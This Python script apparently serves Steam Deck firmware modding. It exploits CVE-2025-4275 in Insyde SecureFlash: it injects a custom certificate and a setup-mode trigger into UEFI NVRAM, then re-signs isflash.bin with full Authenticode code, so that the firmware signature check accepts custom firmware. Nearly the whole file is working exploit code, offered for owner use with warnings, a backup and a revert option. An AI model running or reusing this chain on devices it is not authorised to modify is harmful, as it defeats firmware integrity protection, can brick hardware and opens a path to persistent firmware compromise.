#!/usr/bin/env python3
"""
SecureFlash Re-sign Utility
============================
Re-signs isflash.bin on the ESP with a custom certificate and injects
SecureFlash NVRAM variables (CVE-2025-4275) to complete the three-step
chain required for custom firmware flashing.

The three steps (based on Hydroph0bia PoC):
  1. Inject custom cert into SecureFlashCertData (non-volatile NVRAM)
  2. Set SecureFlashSetupMode=1 (non-volatile NVRAM trigger)
  3. Re-sign isflash.bin with the same custom cert

EXPERIMENTAL: not tested on hardware. A failed flash can brick the device, so
have an SPI programmer and a dump of your own chip before trying it.

Run AFTER h2offt has staged firmware, BEFORE rebooting. Keep signing_cert.der
(saved with the signed .fd) next to the key file.

Usage:
  # Stage firmware with h2offt first:
  sudo /usr/share/jupiter_bios_updater/h2offt firmware.fd -all

  # Then re-sign isflash.bin and inject NVRAM variables:
  sudo python3 secureflash_resign.py --key signing_key.pem

  # To revert (remove NVRAM variables):
  sudo python3 secureflash_resign.py --revert

Requires: Python 3.8+, cryptography library (pip install cryptography)
Must be run as root on the Steam Deck (SteamOS Desktop Mode).

Reference:
  CVE-2025-4275 — https://www.kb.cert.org/vuls/id/211341
  SD-APCB-Tool  — https://github.com/djanice1980/SD-APCB-Tool
"""

import argparse
import hashlib
import os
import shutil
import struct
import subprocess
import sys


# ============================================================================
# Constants
# ============================================================================

SCRIPT_VERSION = "1.1.0"

# SecureFlash NVRAM variable GUID (from Hydroph0bia PoC)
SECUREFLASH_GUID = "382af2bb-ffff-abcd-aaee-cce099338877"

CERT_VAR_NAME = "SecureFlashCertData"
MODE_VAR_NAME = "SecureFlashSetupMode"

EFIVARFS_PATH = "/sys/firmware/efi/efivars"
CERT_VAR_PATH = f"{EFIVARFS_PATH}/{CERT_VAR_NAME}-{SECUREFLASH_GUID}"
MODE_VAR_PATH = f"{EFIVARFS_PATH}/{MODE_VAR_NAME}-{SECUREFLASH_GUID}"

# UEFI variable attributes: NV|BS|RT (non-volatile, boot service, runtime access)
NV_BS_RT_ATTRS = struct.pack('<I', 0x00000007)

# EFI_CERT_X509_GUID for EFI_SIGNATURE_LIST
EFI_CERT_X509_GUID = bytes([
    0xa1, 0x59, 0xc0, 0xa5, 0xe4, 0x94, 0xa7, 0x4a,
    0x87, 0xb5, 0xab, 0x15, 0x5c, 0x2b, 0xf0, 0x72
])

# SD-APCB-Tool signer GUID (owner identifier in ESL)
SD_APCB_OWNER_GUID = bytes([
    0x50, 0x41, 0x44, 0x53, 0x42, 0x43, 0x4f, 0x54,
    0x4f, 0x4c, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01
])

# OIDs used in Authenticode signatures
_OID_PKCS7_SIGNED_DATA = '1.2.840.113549.1.7.2'
_OID_SPC_INDIRECT_DATA = '1.3.6.1.4.1.311.2.1.4'
_OID_SPC_PE_IMAGE_DATA = '1.3.6.1.4.1.311.2.1.15'
_OID_SPC_SP_OPUS_INFO  = '1.3.6.1.4.1.311.2.1.12'
_OID_SHA256            = '2.16.840.1.101.3.4.2.1'
_OID_RSA_ENCRYPTION    = '1.2.840.113549.1.1.1'
_OID_CONTENT_TYPE      = '1.2.840.113549.1.9.3'
_OID_MESSAGE_DIGEST    = '1.2.840.113549.1.9.4'

# Known ESP mount points on SteamOS and other Linux distros
ESP_MOUNT_CANDIDATES = [
    "/esp",
    "/boot/efi",
    "/efi",
    "/boot",
]

# isflash.bin path relative to ESP root
ISFLASH_REL_PATH = "EFI/Insyde/isflash.bin"


# ============================================================================
# Output helpers
# ============================================================================

def _status(tag: str, msg: str):
    colors = {"OK": "\033[92m", "FAIL": "\033[91m", "WARN": "\033[93m",
              "INFO": "\033[96m", "SKIP": "\033[90m", "STEP": "\033[95m"}
    c = colors.get(tag, "")
    print(f"  [{c}{tag:4s}\033[0m] {msg}")


def _abort(msg: str):
    _status("FAIL", msg)
    sys.exit(1)


# ============================================================================
# DER / ASN.1 encoding helpers (pure Python, from sd_apcb_tool.py)
# ============================================================================

def _der_length(length):
    if length < 0x80:
        return bytes([length])
    encoded = length.to_bytes((length.bit_length() + 7) // 8, 'big')
    return bytes([0x80 | len(encoded)]) + encoded


def _der_tag(tag, content):
    return bytes([tag]) + _der_length(len(content)) + content


def _der_sequence(content):
    return _der_tag(0x30, content)


def _der_set(content):
    return _der_tag(0x31, content)


def _der_oid(oid_str):
    parts = [int(x) for x in oid_str.split('.')]
    encoded = bytes([40 * parts[0] + parts[1]])
    for val in parts[2:]:
        if val < 128:
            encoded += bytes([val])
        else:
            octets = []
            while val > 0:
                octets.append(val & 0x7F)
                val >>= 7
            for i in range(len(octets) - 1, 0, -1):
                encoded += bytes([octets[i] | 0x80])
            encoded += bytes([octets[0]])
    return _der_tag(0x06, encoded)


def _der_integer(value):
    if isinstance(value, int):
        if value == 0:
            return _der_tag(0x02, b'\x00')
        byte_len = (value.bit_length() + 8) // 8
        b = value.to_bytes(byte_len, 'big')
        if b[0] & 0x80:
            b = b'\x00' + b
        return _der_tag(0x02, b)
    return _der_tag(0x02, value)


def _der_octet_string(data):
    return _der_tag(0x04, data)


def _der_null():
    return b'\x05\x00'


def _der_context(tag_num, content, constructed=True):
    tag_byte = 0xA0 | tag_num if constructed else 0x80 | tag_num
    return bytes([tag_byte]) + _der_length(len(content)) + content


def _der_utctime(dt):
    s = dt.strftime('%y%m%d%H%M%SZ').encode()
    return _der_tag(0x17, s)


# ============================================================================
# ESL (EFI_SIGNATURE_LIST) builder
# ============================================================================

def build_esl(cert_der: bytes) -> bytes:
    """Build EFI_SIGNATURE_LIST containing one X.509 certificate.

    Returns bytes with 4-byte efivarfs attribute prefix + ESL data.
    """
    sig_data = SD_APCB_OWNER_GUID + cert_der
    sig_size = 16 + len(cert_der)
    header_size = 16 + 4 + 4 + 4   # SignatureType + ListSize + HeaderSize + SigSize
    list_size = header_size + sig_size
    esl = (
        EFI_CERT_X509_GUID +
        struct.pack('<I', list_size) +
        struct.pack('<I', 0) +
        struct.pack('<I', sig_size) +
        sig_data
    )
    return NV_BS_RT_ATTRS + esl


# ============================================================================
# PE Authenticode signing (simplified — no _IFLASH handling)
# ============================================================================

def _compute_pe_checksum(data):
    """Compute PE checksum (same algorithm as Windows MapFileAndCheckSum)."""
    pe_offset = struct.unpack_from('<I', data, 0x3C)[0]
    checksum_offset = pe_offset + 4 + 20 + 64

    checksum = 0
    remainder = len(data) % 4
    for i in range(0, len(data) - remainder, 4):
        if i == checksum_offset:
            continue
        val = struct.unpack_from('<I', data, i)[0]
        checksum = (checksum & 0xFFFFFFFF) + val + (checksum >> 32)
        checksum = (checksum & 0xFFFF) + (checksum >> 16)

    if remainder:
        val = int.from_bytes(data[-(remainder):] + b'\x00' * (4 - remainder), 'little')
        checksum = (checksum & 0xFFFFFFFF) + val + (checksum >> 32)
        checksum = (checksum & 0xFFFF) + (checksum >> 16)

    checksum = (checksum & 0xFFFF) + (checksum >> 16)
    return (checksum + len(data)) & 0xFFFFFFFF


def _compute_authenticode_hash(data):
    """Compute the Authenticode PE hash per Microsoft's specification."""
    pe_offset = struct.unpack_from('<I', data, 0x3C)[0]
    coff_start = pe_offset + 4
    num_sections = struct.unpack_from('<H', data, coff_start + 2)[0]
    opt_header_size = struct.unpack_from('<H', data, coff_start + 16)[0]

    opt_start = coff_start + 20
    magic = struct.unpack_from('<H', data, opt_start)[0]
    checksum_offset = opt_start + 64
    dd_start = opt_start + (112 if magic == 0x20B else 96)
    secdir_offset = dd_start + 32

    size_of_headers = struct.unpack_from('<I', data, opt_start + 60)[0]
    section_table_offset = opt_start + opt_header_size

    h = hashlib.sha256()
    h.update(data[:checksum_offset])
    h.update(data[checksum_offset + 4:secdir_offset])
    h.update(data[secdir_offset + 8:size_of_headers])

    sections = []
    for i in range(num_sections):
        sec_off = section_table_offset + i * 40
        raw_size = struct.unpack_from('<I', data, sec_off + 16)[0]
        raw_ptr = struct.unpack_from('<I', data, sec_off + 20)[0]
        if raw_size > 0:
            sections.append((raw_ptr, raw_size))
    sections.sort(key=lambda s: s[0])

    sum_of_bytes_hashed = size_of_headers
    for ptr, size in sections:
        h.update(data[ptr:ptr + size])
        end = ptr + size
        if end > sum_of_bytes_hashed:
            sum_of_bytes_hashed = end

    file_end = len(data)
    if sum_of_bytes_hashed < file_end:
        h.update(data[sum_of_bytes_hashed:file_end])

    return h.digest()


def _build_spc_indirect_data(pe_hash):
    """Build SPC_INDIRECT_DATA_CONTENT for Authenticode."""
    spc_flags = _der_tag(0x03, bytes([0x00]))
    spc_link = _der_context(0, b'', constructed=False)
    spc_file = _der_context(2, spc_link)
    spc_pe_data = _der_sequence(spc_flags + _der_context(0, spc_file))
    spc_attr = _der_sequence(_der_oid(_OID_SPC_PE_IMAGE_DATA) + spc_pe_data)
    digest_algo = _der_sequence(_der_oid(_OID_SHA256) + _der_null())
    digest_info = _der_sequence(digest_algo + _der_octet_string(pe_hash))
    inner_content = spc_attr + digest_info
    return _der_sequence(inner_content), inner_content


def _build_auth_attrs(spc_inner_content):
    """Build authenticated attributes for PKCS#7 signer info."""
    attr_opus = _der_sequence(
        _der_oid(_OID_SPC_SP_OPUS_INFO) +
        _der_set(_der_sequence(b'')))
    attr_ct = _der_sequence(
        _der_oid(_OID_CONTENT_TYPE) + _der_set(_der_oid(_OID_SPC_INDIRECT_DATA)))
    content_hash = hashlib.sha256(spc_inner_content).digest()
    attr_md = _der_sequence(
        _der_oid(_OID_MESSAGE_DIGEST) + _der_set(_der_octet_string(content_hash)))
    attrs = sorted([attr_opus, attr_ct, attr_md], key=lambda x: x)
    return b''.join(attrs)


def _build_pkcs7(pe_hash, cert_der, private_key):
    """Build complete PKCS#7 SignedData for Authenticode."""
    from cryptography.hazmat.primitives import hashes as _hashes
    from cryptography.hazmat.primitives.asymmetric import padding as _padding
    from cryptography import x509 as _x509

    cert = _x509.load_der_x509_certificate(cert_der)
    serial = cert.serial_number
    issuer_der = cert.issuer.public_bytes()

    spc_content, spc_inner = _build_spc_indirect_data(pe_hash)
    content_info = _der_sequence(
        _der_oid(_OID_SPC_INDIRECT_DATA) + _der_context(0, spc_content))
    sha256_algo = _der_sequence(_der_oid(_OID_SHA256) + _der_null())
    digest_algos = _der_set(sha256_algo)
    certificates = _der_context(0, cert_der)

    auth_attrs_content = _build_auth_attrs(spc_inner)
    attrs_for_signing = _der_set(auth_attrs_content)
    signature = private_key.sign(attrs_for_signing, _padding.PKCS1v15(), _hashes.SHA256())

    issuer_and_serial = _der_sequence(issuer_der + _der_integer(serial))
    rsa_algo = _der_sequence(_der_oid(_OID_RSA_ENCRYPTION) + _der_null())

    signer_info = _der_sequence(
        _der_integer(1) + issuer_and_serial + sha256_algo +
        _der_context(0, auth_attrs_content) + rsa_algo +
        _der_octet_string(signature))

    signed_data = _der_sequence(
        _der_integer(1) + digest_algos + content_info + certificates + _der_set(signer_info))

    return _der_sequence(
        _der_oid(_OID_PKCS7_SIGNED_DATA) + _der_context(0, signed_data))


def _build_win_certificate(pkcs7_blob):
    """Build a WIN_CERTIFICATE structure (8-byte aligned) from a PKCS#7 blob."""
    wc_len = (8 + len(pkcs7_blob) + 7) & ~7
    win_cert = struct.pack('<IHH', wc_len, 0x0200, 0x0002) + pkcs7_blob
    win_cert += b'\x00' * (wc_len - len(win_cert))
    return win_cert


def sign_pe(data_in: bytes, private_key, cert_der: bytes) -> bytes:
    """Sign a PE file with PE Authenticode (no _IFLASH handling).

    This is a simplified version for isflash.bin which is a standard
    UEFI application without Insyde _IFLASH structures.
    """
    data = bytearray(data_in)

    if data[:2] != b'MZ':
        raise ValueError("Not a valid PE file (no MZ header)")
    pe_offset = struct.unpack_from('<I', data, 0x3C)[0]
    if data[pe_offset:pe_offset+4] != b'PE\x00\x00':
        raise ValueError("Invalid PE signature")

    opt_start = pe_offset + 4 + 20
    magic = struct.unpack_from('<H', data, opt_start)[0]
    checksum_offset = opt_start + 64
    dd_start = opt_start + (112 if magic == 0x20B else 96)
    secdir_offset = dd_start + 32

    # Strip existing PE Authenticode signature
    old_va = struct.unpack_from('<I', data, secdir_offset)[0]
    old_sz = struct.unpack_from('<I', data, secdir_offset + 4)[0]
    if old_va > 0 and old_va < len(data):
        data = data[:old_va]
    # The certificate table must start on an 8-byte boundary
    data.extend(b'\x00' * (-len(data) % 8))

    # Clear fields for hash computation
    struct.pack_into('<I', data, secdir_offset, 0)
    struct.pack_into('<I', data, secdir_offset + 4, 0)
    struct.pack_into('<I', data, checksum_offset, 0)

    # Compute Authenticode hash
    pe_hash = _compute_authenticode_hash(bytes(data))

    # Build PKCS#7 and WIN_CERTIFICATE
    pkcs7 = _build_pkcs7(pe_hash, cert_der, private_key)
    win_cert = _build_win_certificate(pkcs7)

    # Append certificate
    cert_offset = len(data)
    struct.pack_into('<I', data, secdir_offset, cert_offset)
    struct.pack_into('<I', data, secdir_offset + 4, len(win_cert))
    data.extend(win_cert)

    # Compute and write PE checksum
    checksum = _compute_pe_checksum(bytes(data))
    struct.pack_into('<I', data, checksum_offset, checksum)

    # Self-check
    verify_data = bytearray(data[:cert_offset])
    struct.pack_into('<I', verify_data, secdir_offset, 0)
    struct.pack_into('<I', verify_data, secdir_offset + 4, 0)
    struct.pack_into('<I', verify_data, checksum_offset, 0)
    verify_hash = _compute_authenticode_hash(bytes(verify_data))
    if verify_hash != pe_hash:
        raise RuntimeError(f"Self-check FAILED: hash mismatch")

    return bytes(data)


# ============================================================================
# ESP / isflash.bin discovery
# ============================================================================

def load_cert_der(cert_path: str) -> bytes:
    """Read an X.509 certificate as DER from a .der file or an .esl made by build_esl()."""
    with open(cert_path, 'rb') as f:
        blob = f.read()
    if cert_path.lower().endswith('.esl'):
        # 4 attribute bytes + 28 byte list header + 16 byte owner GUID, then the cert
        if blob[4:20] != EFI_CERT_X509_GUID or len(blob) <= 48:
            raise ValueError(f"Not an X.509 signature list: {cert_path}")
        blob = blob[48:]
    return blob


def find_esp_mount() -> str:
    """Find the EFI System Partition mount point."""
    for path in ESP_MOUNT_CANDIDATES:
        efi_dir = os.path.join(path, "EFI")
        if os.path.isdir(efi_dir):
            return path
    # Try reading /etc/fstab or /proc/mounts
    try:
        with open('/proc/mounts', 'r') as f:
            for line in f:
                parts = line.split()
                if len(parts) >= 3 and parts[2] == 'vfat':
                    efi_dir = os.path.join(parts[1], "EFI")
                    if os.path.isdir(efi_dir):
                        return parts[1]
    except (FileNotFoundError, PermissionError):
        pass
    return None


def find_isflash(esp_mount: str) -> str:
    """Find isflash.bin on the ESP."""
    path = os.path.join(esp_mount, ISFLASH_REL_PATH)
    if os.path.isfile(path):
        return path
    # Case-insensitive search
    insyde_dir = os.path.join(esp_mount, "EFI", "Insyde")
    if not os.path.isdir(insyde_dir):
        # Try case variations
        efi_dir = os.path.join(esp_mount, "EFI")
        if os.path.isdir(efi_dir):
            for name in os.listdir(efi_dir):
                if name.lower() == "insyde":
                    insyde_dir = os.path.join(efi_dir, name)
                    break
    if os.path.isdir(insyde_dir):
        for name in os.listdir(insyde_dir):
            if name.lower() == "isflash.bin":
                return os.path.join(insyde_dir, name)
    return None


# ============================================================================
# NVRAM operations
# ============================================================================

def _read_efivar(path: str):
    """Read a UEFI variable from efivarfs. Returns (attrs, data) or (None, None)."""
    try:
        with open(path, 'rb') as f:
            raw = f.read()
        if len(raw) < 4:
            return None, None
        attrs = struct.unpack_from('<I', raw, 0)[0]
        return attrs, raw[4:]
    except (FileNotFoundError, PermissionError, OSError):
        return None, None


def _remove_efivar(path: str, name: str) -> bool:
    """Remove a single efivar. Returns True on success."""
    if not os.path.exists(path):
        return True
    try:
        subprocess.run(['chattr', '-i', path], capture_output=True, timeout=10)
    except (FileNotFoundError, subprocess.TimeoutExpired):
        pass
    try:
        os.unlink(path)
        return True
    except OSError as e:
        _status("FAIL", f"Could not remove {name}: {e}")
        _status("INFO", f"Try: sudo chattr -i {path} && sudo rm {path}")
        return False


def inject_nvram(esl_blob: bytes):
    """Write SecureFlashCertData and SecureFlashSetupMode to NVRAM."""
    # Existing variables are immutable in efivarfs, so clear them first. Otherwise
    # the write fails and looks like patched firmware.
    if not revert_nvram(quiet=True):
        _abort("Could not replace the existing SecureFlash variables.")

    # Write SecureFlashCertData
    try:
        with open(CERT_VAR_PATH, 'wb') as f:
            f.write(esl_blob)
    except PermissionError:
        _abort("Permission denied writing to NVRAM.\n"
               "         Device may be patched against CVE-2025-4275.\n"
               "         Use a SPI programmer instead.")
    except OSError as e:
        if e.errno == 1:
            _abort("NVRAM write blocked (EPERM). Firmware has been patched.\n"
                   "         CVE-2025-4275 is no longer exploitable.\n"
                   "         Use a SPI programmer instead.")
        _abort(f"NVRAM write failed: {e}")

    attrs, data = _read_efivar(CERT_VAR_PATH)
    if data != esl_blob[4:]:
        _abort("Certificate injection failed: the variable does not read back correctly.")
    _status("OK", "SecureFlashCertData injected into NVRAM.")

    # Set SecureFlashSetupMode trigger
    mode_blob = NV_BS_RT_ATTRS + b'\x01'
    try:
        with open(MODE_VAR_PATH, 'wb') as f:
            f.write(mode_blob)
    except OSError as e:
        _abort(f"Could not set SecureFlashSetupMode: {e}")

    attrs, data = _read_efivar(MODE_VAR_PATH)
    if attrs is not None and len(data) >= 1 and data[0] == 1:
        _status("OK", "SecureFlashSetupMode trigger set (value=1).")
    else:
        _abort("SecureFlashSetupMode does not read back correctly.")


def revert_nvram(quiet: bool = False):
    """Remove SecureFlash NVRAM variables."""
    has_cert = os.path.exists(CERT_VAR_PATH)
    has_mode = os.path.exists(MODE_VAR_PATH)
    if not has_cert and not has_mode:
        if not quiet:
            _status("SKIP", "No SecureFlash variables found in NVRAM.")
        return True
    success = True
    if has_cert:
        if _remove_efivar(CERT_VAR_PATH, "SecureFlashCertData"):
            _status("OK", "SecureFlashCertData removed.")
        else:
            success = False
    if has_mode:
        if _remove_efivar(MODE_VAR_PATH, "SecureFlashSetupMode"):
            _status("OK", "SecureFlashSetupMode removed.")
        else:
            success = False
    return success


# ============================================================================
# Main
# ============================================================================

def main():
    parser = argparse.ArgumentParser(
        description="Re-sign isflash.bin and inject SecureFlash NVRAM variables",
        epilog="Run AFTER h2offt staging, BEFORE rebooting.")
    parser.add_argument('--key', metavar='KEY_PEM',
                        help='Path to RSA private key PEM file (from sd_apcb_tool.py --sign)')
    parser.add_argument('--cert', metavar='CERT_DER',
                        help='Certificate the firmware was signed with, .der or .esl '
                             '(default: signing_cert.der next to the key)')
    parser.add_argument('--revert', action='store_true',
                        help='Remove SecureFlash NVRAM variables and exit')
    parser.add_argument('--esp', metavar='MOUNT',
                        help='ESP mount point (auto-detected if omitted)')
    parser.add_argument('--dry-run', action='store_true',
                        help='Show what would be done without making changes')
    args = parser.parse_args()

    print(f"\n  SecureFlash Re-sign Utility v{SCRIPT_VERSION}")
    print(f"  {'=' * 42}\n")

    # Revert mode
    if args.revert:
        _status("STEP", "Reverting SecureFlash NVRAM variables...")
        if revert_nvram():
            _status("OK", "Revert complete. Safe to reboot normally.")
        else:
            _status("WARN", "Some variables could not be removed.")
        return

    # Check requirements
    if os.geteuid() != 0:
        _abort("This script must be run as root (sudo).")

    if not os.path.isdir(EFIVARFS_PATH):
        _abort(f"efivarfs not found at {EFIVARFS_PATH}.\n"
               "         Is this a UEFI system?")

    if not args.key:
        _abort("--key is required. Provide the signing_key.pem generated\n"
               "         by sd_apcb_tool.py --sign.")

    if not os.path.isfile(args.key):
        _abort(f"Key file not found: {args.key}")

    # Load key and cert
    _status("STEP", "Loading signing key...")
    try:
        from cryptography.hazmat.primitives.serialization import load_pem_private_key
        from cryptography import x509 as _x509
    except ImportError:
        _abort("cryptography library not installed.\n"
               "         Install with: pip install cryptography")

    with open(args.key, 'rb') as f:
        key_pem = f.read()
    private_key = load_pem_private_key(key_pem, password=None)

    # The certificate must be the one the firmware was signed with. A new one
    # would not match, so never generate it here.
    key_dir = os.path.dirname(args.key) or '.'
    cert_path = args.cert or next(
        (p for p in (os.path.join(key_dir, n) for n in ('signing_cert.der', 'signing_cert.esl'))
         if os.path.isfile(p)), None)
    if not cert_path or not os.path.isfile(cert_path):
        _abort("Certificate not found. Copy signing_cert.der from the folder where\n"
               "         sd_apcb_tool.py saved the signed .fd, next to the key file.")
    try:
        cert_der = load_cert_der(cert_path)
        cert_public = _x509.load_der_x509_certificate(cert_der).public_key().public_numbers()
    except (ValueError, AttributeError) as e:
        _abort(f"Could not read certificate {cert_path}: {e}")
    if cert_public != private_key.public_key().public_numbers():
        _abort(f"{cert_path} does not belong to {args.key}.")
    _status("OK", f"Certificate: {cert_path}")

    _status("OK", f"Key loaded: RSA-{private_key.key_size}")

    # Find ESP
    _status("STEP", "Locating ESP and isflash.bin...")
    esp_mount = args.esp or find_esp_mount()
    if not esp_mount:
        _abort("Could not find ESP mount point.\n"
               "         Specify with --esp /path/to/esp")

    _status("OK", f"ESP found: {esp_mount}")

    # Find isflash.bin
    isflash_path = find_isflash(esp_mount)
    if not isflash_path:
        _abort(f"isflash.bin not found on ESP.\n"
               "         Has h2offt staged the firmware? Run h2offt first:\n"
               "           sudo /usr/share/jupiter_bios_updater/h2offt firmware.fd -all")

    _status("OK", f"isflash.bin found: {isflash_path}")

    # Read isflash.bin
    with open(isflash_path, 'rb') as f:
        isflash_data = f.read()

    _status("INFO", f"isflash.bin size: {len(isflash_data):,} bytes")

    # Verify it's a PE file
    if isflash_data[:2] != b'MZ':
        _abort("isflash.bin is not a valid PE file.")

    # Check if already signed with our cert
    pe_off = struct.unpack_from('<I', isflash_data, 0x3C)[0]
    opt_start = pe_off + 4 + 20
    magic = struct.unpack_from('<H', isflash_data, opt_start)[0]
    dd_start = opt_start + (112 if magic == 0x20B else 96)
    secdir_off = dd_start + 32
    old_sec_va = struct.unpack_from('<I', isflash_data, secdir_off)[0]
    old_sec_sz = struct.unpack_from('<I', isflash_data, secdir_off + 4)[0]

    if old_sec_va > 0:
        _status("INFO", f"Existing PE signature at 0x{old_sec_va:X} ({old_sec_sz} bytes)")
    else:
        _status("INFO", "No existing PE signature found.")

    if args.dry_run:
        _status("INFO", "Dry run — would re-sign isflash.bin and inject NVRAM.")
        return

    # Back up original isflash.bin
    backup_path = isflash_path + ".orig"
    if not os.path.exists(backup_path):
        shutil.copy2(isflash_path, backup_path)
        _status("OK", f"Backup saved: {backup_path}")
    else:
        _status("SKIP", f"Backup already exists: {backup_path}")

    # Re-sign isflash.bin
    _status("STEP", "Re-signing isflash.bin with custom certificate...")
    try:
        signed_isflash = sign_pe(isflash_data, private_key, cert_der)
    except Exception as e:
        _abort(f"Failed to sign isflash.bin: {e}")

    _status("OK", f"isflash.bin signed ({len(signed_isflash):,} bytes)")

    # NVRAM first, then isflash.bin. If either fails, undo both so a reboot does
    # not start a half-prepared update.
    try:
        _status("STEP", "Injecting SecureFlash NVRAM variables...")
        inject_nvram(build_esl(cert_der))
        with open(isflash_path, 'wb') as f:
            f.write(signed_isflash)
            f.flush()
            os.fsync(f.fileno())
        with open(isflash_path, 'rb') as f:
            if f.read() != signed_isflash:
                raise OSError("isflash.bin does not read back correctly")
    except (SystemExit, OSError) as e:
        if isinstance(e, OSError):
            _status("FAIL", f"Could not write isflash.bin: {e}")
        _status("STEP", "Undoing changes...")
        cleared = revert_nvram(quiet=True)
        try:
            with open(isflash_path, 'wb') as f:
                f.write(isflash_data)
            restored = True
        except OSError as e2:
            _status("FAIL", f"Could not restore isflash.bin: {e2}")
            restored = False
        if cleared and restored:
            _status("OK", "Original isflash.bin restored and NVRAM variables removed.")
        else:
            _status("WARN", "Undo incomplete. Do not reboot until this is resolved.")
        sys.exit(1)
    _status("OK", f"Re-signed isflash.bin written to {isflash_path}")

    # Summary
    print()
    _status("OK", "All three steps complete:")
    print("         1. SecureFlashCertData → custom cert injected")
    print("         2. SecureFlashSetupMode → trigger set")
    print("         3. isflash.bin → re-signed with custom cert")
    print()
    _status("STEP", "NEXT: Reboot to trigger the firmware flash:")
    print("         sudo reboot")
    print()
    _status("INFO", "If the flash fails (hang at logo), power cycle and run:")
    print(f"         sudo python3 {os.path.basename(__file__)} --revert")
    print()


if __name__ == '__main__':
    main()
